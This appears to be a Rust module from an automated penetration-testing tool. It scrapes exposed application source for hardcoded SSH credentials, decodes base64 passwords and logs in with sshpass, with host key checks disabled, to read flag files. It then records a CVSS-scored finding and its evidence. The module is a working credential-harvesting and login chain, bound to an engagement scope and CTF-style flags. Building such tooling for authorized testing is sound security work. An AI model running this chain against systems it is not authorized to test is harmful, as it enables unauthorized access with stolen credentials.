//! Source-disclosed SSH credentials.
//!
//! Some applications expose their own source and hardcode a service account.
//! This module extracts the username/base64 password, logs in over SSH (via
//! WSL sshpass), reads the flag, and records the proof.

use std::path::PathBuf;
use std::process::Command;
use std::sync::Arc;
use std::time::Duration;

use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD, URL_SAFE, URL_SAFE_NO_PAD};
use base64::Engine as _;
use chrono::Utc;
use regex::Regex;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum SshChainError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct SshChainInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
}

#[derive(Debug, Clone, Default)]
pub struct SshChainSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

pub async fn run(input: SshChainInput) -> Result<SshChainSummary, SshChainError> {
    let Ok(port) = std::env::var("DEADHAND_SSH_PORT") else {
        return Ok(SshChainSummary::default());
    };
    let host = std::env::var("DEADHAND_SSH_HOST").unwrap_or_else(|_| "localhost".to_string());
    let target = Url::parse(&input.target)
        .map_err(|error| SshChainError::Setup(format!("{}: {error}", input.target)))?;
    input.scope.check_url(&target)?;

    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| SshChainError::Setup(error.to_string()))?;
    let mut summary = SshChainSummary::default();
    let mut source = String::new();
    for path in ["/source", "/app.py", "/source.py", "/main.py"] {
        summary.attempted += 1;
        let Ok(url) = target.join(path) else {
            continue;
        };
        let Ok(response) = client.get(url).send().await else {
            continue;
        };
        let text = response.text().await.unwrap_or_default();
        if text.len() > source.len() {
            source = text;
        }
    }
    let Some((username, password)) = parse_credentials(&source) else {
        summary
            .notes
            .push("no SSH credentials found in disclosed source".to_string());
        return Ok(summary);
    };
    summary
        .notes
        .push(format!("SSH source credentials for {username}"));

    let escaped_password = password.replace('\'', "'\\''");
    let command = format!(
        "sshpass -p '{escaped_password}' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 -p {port} {username}@{host} 'cat FLAG.txt /home/{username}/FLAG.txt /FLAG.txt /flag 2>/dev/null'"
    );
    let output = Command::new("wsl")
        .args(["-d", "Ubuntu-26.04", "--", "bash", "-lc", &command])
        .output()?;
    summary.attempted += 1;
    let stdout = String::from_utf8_lossy(&output.stdout).to_string();
    let stderr = String::from_utf8_lossy(&output.stderr).to_string();
    let Some(flag) = dh_core::flag::find_flag(&stdout) else {
        summary.notes.push(format!(
            "SSH login/read failed: {}",
            dh_distill::redact::redact(&stderr)
                .chars()
                .take(240)
                .collect::<String>()
        ));
        return Ok(summary);
    };
    let finding = create_finding(&input, &username, &flag)?;
    summary.flag = Some(flag);
    summary.finding_id = Some(finding);
    Ok(summary)
}

fn parse_credentials(source: &str) -> Option<(String, String)> {
    let username = Regex::new(r#"username\s*=\s*['"]([^'"]+)['"]"#)
        .ok()?
        .captures(source)?
        .get(1)?
        .as_str()
        .to_string();
    let password_re = Regex::new(
        r#"password\s*=\s*base64\.b64decode\(b['"]([^'"]+)['"]\)\.decode\(['"]utf-8['"]\)\s*\+\s*['"]([^'"]*)['"]"#,
    )
    .ok()?;
    let mut password = None;
    if let Some(captures) = password_re.captures(source) {
        let encoded = captures.get(1)?.as_str();
        let suffix = captures.get(2).map(|value| value.as_str()).unwrap_or("");
        for engine in [&STANDARD, &STANDARD_NO_PAD, &URL_SAFE, &URL_SAFE_NO_PAD] {
            if let Ok(bytes) = engine.decode(encoded) {
                if let Ok(decoded) = String::from_utf8(bytes) {
                    password = Some(format!("{decoded}{suffix}"));
                    break;
                }
            }
        }
    }
    if password.is_none() {
        password = Regex::new(r#"password\s*=\s*['"]([^'"]+)['"]"#)
            .ok()?
            .captures(source)
            .and_then(|captures| captures.get(1))
            .map(|value| value.as_str().to_string());
    }
    Some((username, password?))
}

fn create_finding(
    input: &SshChainInput,
    username: &str,
    flag: &str,
) -> Result<FindingId, SshChainError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| SshChainError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("source-disclosed SSH credential for {username}"),
        class: VulnClass::DefaultCredentials,
        cwe: Some("CWE-798".to_string()),
        endpoint_id: None,
        param: Some("source".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A hardcoded service password was exposed by the application source and accepted by SSH, disclosing the flag."
                .to_string(),
        ),
        remediation: Some(
            "Remove credentials from source, rotate the account password, and use key-based authentication."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "ssh-chain".to_string(),
        validated_by: Some("ssh-chain".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"username": username, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("ssh-chain-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "ssh-chain"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "ssh-chain",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "username": username}),
    )?;
    Ok(finding.id)
}
